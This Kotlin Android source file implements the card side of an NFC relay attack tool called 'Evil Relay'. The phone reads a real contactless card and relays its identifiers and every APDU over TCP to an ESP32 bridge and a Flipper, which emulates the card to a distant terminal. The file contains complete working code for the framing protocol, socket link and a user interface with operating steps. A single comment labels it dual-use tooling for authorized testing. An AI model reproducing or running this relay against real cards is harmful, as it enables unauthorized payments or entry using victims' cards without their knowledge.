package com.valkyrie.companion

import androidx.core.content.edit
import android.app.Activity
import android.nfc.NfcAdapter
import android.nfc.Tag
import android.nfc.tech.IsoDep
import android.nfc.tech.NfcA
import android.os.Bundle
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.DisposableEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.setValue
import androidx.compose.ui.Modifier
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.valkyrie.companion.ui.Pill
import com.valkyrie.companion.ui.Valkyrie
import com.valkyrie.companion.ui.ValkyrieCard
import com.valkyrie.companion.ui.ValkyrieMono
import java.net.Socket
import java.net.SocketTimeoutException
import kotlin.concurrent.thread

/*
 * Evil Relay — CARD SIDE (reader/leech).
 *
 * This phone reads the REAL card over its NFC field (ISO-DEP) and relays its
 * APDUs over Wi-Fi/TCP to the ESP32 bridge sitting in front of a Flipper running
 * the EvilRelay FAP. The Flipper emulates the card to the terminal; the ESP32 is
 * the TCP SERVER (default 192.168.4.1:5566); this app is the TCP CLIENT.
 *
 * Wire protocol (identical end-to-end over UART and TCP):
 *   frame = [0x5A][type][seq][lenHi][lenLo][payload]
 *     type 1 IDENT  reader->emulator : [uidLen][uid..][atqa0][atqa1][sak][atsLen][ats..]
 *     type 2 REQ    emulator->reader : APDU from the terminal
 *     type 3 RESP   reader->emulator : card response
 *
 * Interop: Flipper-EvilRelay (7h30th3r0n3) + Evil-M5Project ESP32 bridge.
 */

private const val RELAY_PORT = 5566
private const val RELAY_MAGIC = 0x5A.toByte()

private fun sendFrame(out: java.io.OutputStream, type: Int, seq: Int, payload: ByteArray) {
    val len = payload.size
    val hdr = byteArrayOf(
        RELAY_MAGIC, type.toByte(), seq.toByte(),
        ((len shr 8) and 0xFF).toByte(), (len and 0xFF).toByte()
    )
    synchronized(out) {
        out.write(hdr)
        if (len > 0) out.write(payload)
        out.flush()
    }
}

private class Frame(val type: Int, val seq: Int, val payload: ByteArray)

/** Reads exactly n bytes. At a frame boundary a read timeout is rethrown so the
 *  caller can re-check card presence; mid-frame timeouts are swallowed (no desync). */
private fun readN(inp: java.io.InputStream, n: Int, boundary: Boolean): ByteArray? {
    val b = ByteArray(n); var r = 0
    while (r < n) {
        val k = try { inp.read(b, r, n - r) }
        catch (te: SocketTimeoutException) { if (boundary && r == 0) throw te else continue }
        catch (e: Exception) { return null }
        if (k < 0) return null
        r += k
    }
    return b
}

private fun readFrame(inp: java.io.InputStream): Frame? {
    val hdr = readN(inp, 5, true) ?: return null
    if (hdr[0] != RELAY_MAGIC) return null
    val len = ((hdr[3].toInt() and 0xFF) shl 8) or (hdr[4].toInt() and 0xFF)
    val payload = if (len > 0) (readN(inp, len, false) ?: return null) else ByteArray(0)
    return Frame(hdr[1].toInt() and 0xFF, hdr[2].toInt() and 0xFF, payload)
}

/** ATS wrapping the card's real historical bytes (Android does not expose raw ATS).
 *  TL, T0=0x78 (TA1|TB1|TC1, FSCI=8), TA1=0x80, TB1=0xE0 (FWI=14), TC1=0x00, then hist. */
private fun buildAts(hist: ByteArray): ByteArray {
    val body = byteArrayOf(0x78.toByte(), 0x80.toByte(), 0xE0.toByte(), 0x00) + hist
    return byteArrayOf((1 + body.size).toByte()) + body
}

private fun hex(b: ByteArray): String = b.joinToString("") { "%02X".format(it.toInt() and 0xFF) }

/**
 * Card-side NFC relay. Hold the target card to the phone; the terminal taps the Flipper.
 * Dual-use security tooling for authorized relay/relay-resistance testing.
 */
@Composable
fun EvilRelayScreen(onClose: () -> Unit) {
    val ctx = LocalContext.current
    val activity = ctx as? Activity
    val adapter = remember { NfcAdapter.getDefaultAdapter(ctx) }
    val prefs = remember { ctx.getSharedPreferences("valkyrie", android.content.Context.MODE_PRIVATE) }

    var host by remember { mutableStateOf(prefs.getString("evilrelay_ip", "192.168.4.1") ?: "192.168.4.1") }
    var running by remember { mutableStateOf(false) }
    var status by remember { mutableStateOf(if (adapter == null) "No NFC on this phone." else "Idle — set the ESP32 IP and start.") }
    var cardUid by remember { mutableStateOf("—") }
    var apdus by remember { mutableIntStateOf(0) }
    val log = remember { mutableStateListOf<String>() }

    // Cross-thread control. pendingTag is handed from the NFC callback to the link thread.
    val ctrl = remember { RelayCtrl() }

    fun logln(s: String) { log.add(0, s); while (log.size > 80) log.removeAt(log.size - 1) }

    // Relay one card over the open socket. Returns TRUE if the TCP link is still good
    // (card just left or its Android Tag handle went stale — keep the socket, wait for
    // the next card); FALSE only if the SOCKET itself died (reconnect). A stale/removed
    // card must NOT tear down the link, or every presence-check re-dispatch would re-arm
    // the ESP/Flipper (the "Tag is out of date" churn).
    fun serveCard(tag: Tag, sock: Socket): Boolean {
        val iso = IsoDep.get(tag) ?: return true
        val nfca = NfcA.get(tag)
        val out = sock.getOutputStream(); val inp = sock.getInputStream()
        try {
            try { iso.timeout = 5000; iso.connect() } catch (e: Exception) { return true }
            val uid = tag.id ?: ByteArray(0)
            val atqa = nfca?.atqa ?: byteArrayOf(0x04, 0x00)
            val sak = nfca?.sak?.toInt() ?: 0x20
            val ats = buildAts(iso.historicalBytes ?: ByteArray(0))
            cardUid = "UID ${hex(uid)}  SAK %02X".format(sak)
            val ident = ArrayList<Byte>()
            ident.add(uid.size.toByte()); uid.forEach { ident.add(it) }
            ident.add(atqa.getOrElse(0) { 0 }); ident.add(atqa.getOrElse(1) { 0 })
            ident.add(sak.toByte())
            ident.add(ats.size.toByte()); ats.forEach { ident.add(it) }
            try { sendFrame(out, 1, 0, ident.toByteArray()) } catch (e: Exception) { return false }  // socket dead
            status = "Relay active — card linked"
            logln("Card ${hex(uid)} — relay active")
            var count = 0
            while (ctrl.running && !sock.isClosed) {
                val present = try { iso.isConnected } catch (e: Exception) { false }
                if (!present) { if (count > 0) logln("card removed ($count APDU)"); return true }  // keep socket
                val f = try { readFrame(inp) }
                        catch (te: SocketTimeoutException) { continue }   // idle: loop re-checks card presence
                        catch (e: Exception) { return false }              // socket error -> reconnect
                if (f == null) return false                                // socket EOF -> reconnect
                if (f.type == 2) {
                    val resp = try { iso.transceive(f.payload) }
                               catch (e: Exception) { logln("card lost mid-APDU"); return true }  // keep socket
                    try { sendFrame(out, 3, f.seq, resp) } catch (e: Exception) { return false }  // socket dead
                    count++; apdus = count
                    if (count <= 20) logln("APDU #$count  ${f.payload.size}B → ${resp.size}B")
                }
            }
            return true
        } finally { runCatching { iso.close() } }
    }

    // Persistent link thread: hold a TCP connection to the ESP32, relay each presented card.
    fun startLink() {
        if (ctrl.running) return
        ctrl.running = true
        ctrl.thread = thread(name = "evilrelay-link") {
            while (ctrl.running) {
                try {
                    Socket(host, RELAY_PORT).use { sock ->
                        sock.tcpNoDelay = true
                        sock.soTimeout = 700
                        status = "Linked to $host — hold a card"
                        logln("Linked to ESP32 $host:$RELAY_PORT")
                        cardUid = "—"
                        while (ctrl.running && !sock.isClosed) {
                            val tag = ctrl.pendingTag
                            if (tag == null) { Thread.sleep(50); continue }
                            ctrl.pendingTag = null
                            val linkOk = serveCard(tag, sock)
                            if (!linkOk) break   // socket died -> reconnect; card issues keep the link
                            if (ctrl.running) { status = "Linked — hold a card" }
                        }
                    }
                } catch (e: Exception) {
                    status = "No ESP32 at $host — retrying…"
                    logln("link err: ${e.message}")
                }
                if (ctrl.running) try { Thread.sleep(800) } catch (_: Exception) {}
            }
        }
    }

    fun stopLink() {
        ctrl.running = false
        ctrl.pendingTag = null
        ctrl.thread = null
        status = "Stopped."
    }

    // NFC reader-mode is active only while relaying. A 1 s presence check makes card
    // removal / swap register quickly so a fresh IDENT re-arms the emulator.
    DisposableEffect(adapter, activity, running) {
        if (running && adapter != null && activity != null) {
            val opts = Bundle().apply { putInt(NfcAdapter.EXTRA_READER_PRESENCE_CHECK_DELAY, 1000) }
            val cb = NfcAdapter.ReaderCallback { tag: Tag -> ctrl.pendingTag = tag }
            runCatching {
                adapter.enableReaderMode(
                    activity, cb,
                    NfcAdapter.FLAG_READER_NFC_A or NfcAdapter.FLAG_READER_SKIP_NDEF_CHECK, opts
                )
            }
        }
        onDispose { if (adapter != null && activity != null) runCatching { adapter.disableReaderMode(activity) } }
    }

    Column(
        Modifier.fillMaxSize().verticalScroll(rememberScrollState())
            .padding(start = 16.dp, end = 16.dp, top = 2.dp, bottom = 20.dp),
        verticalArrangement = Arrangement.spacedBy(10.dp),
    ) {
        SecHeader("Evil Relay", "NFC RELAY · CARD SIDE", onClose) {
            Pill(if (running) "live" else "idle", if (running) Valkyrie.live else Valkyrie.faint,
                if (running) Valkyrie.liveDim else Valkyrie.surface2, dot = true)
        }
        ValkyrieCard(border = Valkyrie.amber.copy(alpha = 0.5f)) {
            Text(status, color = Valkyrie.fg, fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
        }
        ValkyrieCard {
            Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                OutlinedTextField(
                    host, { host = it.trim(); prefs.edit { putString("evilrelay_ip", host) } },
                    Modifier.fillMaxWidth(), enabled = !running,
                    label = { Text("ESP32 IP (bridge) · port $RELAY_PORT", fontSize = 11.sp) }
                )
                if (!running) SecButton("▶ Start relay", Modifier.fillMaxWidth(), accent = true) {
                    if (adapter == null) { status = "No NFC on this phone."; return@SecButton }
                    apdus = 0; running = true; startLink()
                } else SecButton("■ Stop", Modifier.fillMaxWidth()) { running = false; stopLink() }
                Row(Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                    Column(Modifier.weight(1f)) {
                        Text("CARD", color = Valkyrie.faint, fontSize = 10.sp, fontWeight = FontWeight.SemiBold)
                        Text(cardUid, color = Valkyrie.fg, fontFamily = ValkyrieMono, fontSize = 11.sp)
                    }
                    Column {
                        Text("APDUs", color = Valkyrie.faint, fontSize = 10.sp, fontWeight = FontWeight.SemiBold)
                        Text("$apdus", color = Valkyrie.live, fontFamily = ValkyrieMono, fontSize = 13.sp, fontWeight = FontWeight.Bold)
                    }
                }
                Text(
                    "Flow: terminal ↔ Flipper (emulates) ↔ ESP32 (Wi-Fi) ↔ this phone ↔ real card. " +
                        "Join the ESP32 Wi-Fi, start the EvilRelay FAP, then hold the card here.",
                    color = Valkyrie.faint, fontSize = 10.sp, lineHeight = 14.sp
                )
            }
        }
        if (log.isNotEmpty()) ValkyrieCard {
            Column(verticalArrangement = Arrangement.spacedBy(2.dp)) {
                Text("Log", color = Valkyrie.fg, fontSize = 11.sp, fontWeight = FontWeight.SemiBold)
                log.forEach { Text(it, color = Valkyrie.fg, fontFamily = ValkyrieMono, fontSize = 10.sp, lineHeight = 14.sp) }
            }
        }
        if (adapter != null && !adapter.isEnabled) Text("NFC is off — enable it in system settings.", color = Valkyrie.warn, fontSize = 11.sp)
    }
}

/** Mutable control block shared between the NFC callback and the TCP link thread. */
private class RelayCtrl {
    @Volatile var running = false
    @Volatile var pendingTag: Tag? = null
    @Volatile var thread: Thread? = null
}
